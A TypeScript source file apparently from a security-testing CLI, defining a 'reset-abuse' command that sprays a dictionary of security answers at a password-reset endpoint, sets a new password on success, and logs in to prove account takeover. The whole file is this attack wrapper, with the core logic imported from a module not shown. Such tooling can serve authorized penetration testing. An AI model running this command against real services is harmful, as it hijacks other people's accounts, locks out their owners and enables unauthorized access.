import { command } from "../../cli/shared.js";

export default command({ usage: "reset-abuse <resetUrl> <loginUrl> <outdir>", desc: "static security-answer takeover (spray → reset → login proof)", run: async (ctx) => {    const { positional, flags, out, num, jarr, jobj, jarrObj, resolveProxy } = ctx;
const [resetUrl, loginUrl, dir] = positional as [string, string, string, ...string[]];
const answersFile = flags["answers-file"];
if (typeof answersFile !== "string") { console.error("usage: velric-agent reset-abuse <resetUrl> <loginUrl> <outdir>"); return 2; }
const { probeResetAbuse } = await import("../../domain/resetAbuse.js");
const { readFile: rf } = await import("node:fs/promises");
const answers = (await rf(answersFile, "utf8")).split("\n").map(x => x.trim()).filter(Boolean);
const r = await probeResetAbuse({ resetUrl, loginUrl, email: String(flags.email ?? ""), answers, newPass: String(flags["new-pass"] ?? "VelricProbe99!"), resetTemplate: String(flags["reset-template"] ?? '{"email":"{EMAIL}","answer":"{ANSWER}","new":"{NEWPASS}","repeat":"{NEWPASS}"}'), loginTemplate: String(flags["login-template"] ?? '{"email":"{EMAIL}","password":"{PASS}"}'), outputRoot: dir, headers: await jobj<Record<string, string>>(flags, "headers"), proxy: await resolveProxy(flags), timeoutMs: num(flags.timeout) });
out({ tried: r.tried, acceptedAnswers: r.acceptedAnswers, takeover: r.takeover, hashEcho: r.hashEcho, evidence: r.evidence, artifacts: r.artifacts });
// hit = any dictionary answer accepted (takeover implies it); a reset that never accepts is a miss.
return r.takeover || r.acceptedAnswers.length > 0 ? 0 : 1;
} });
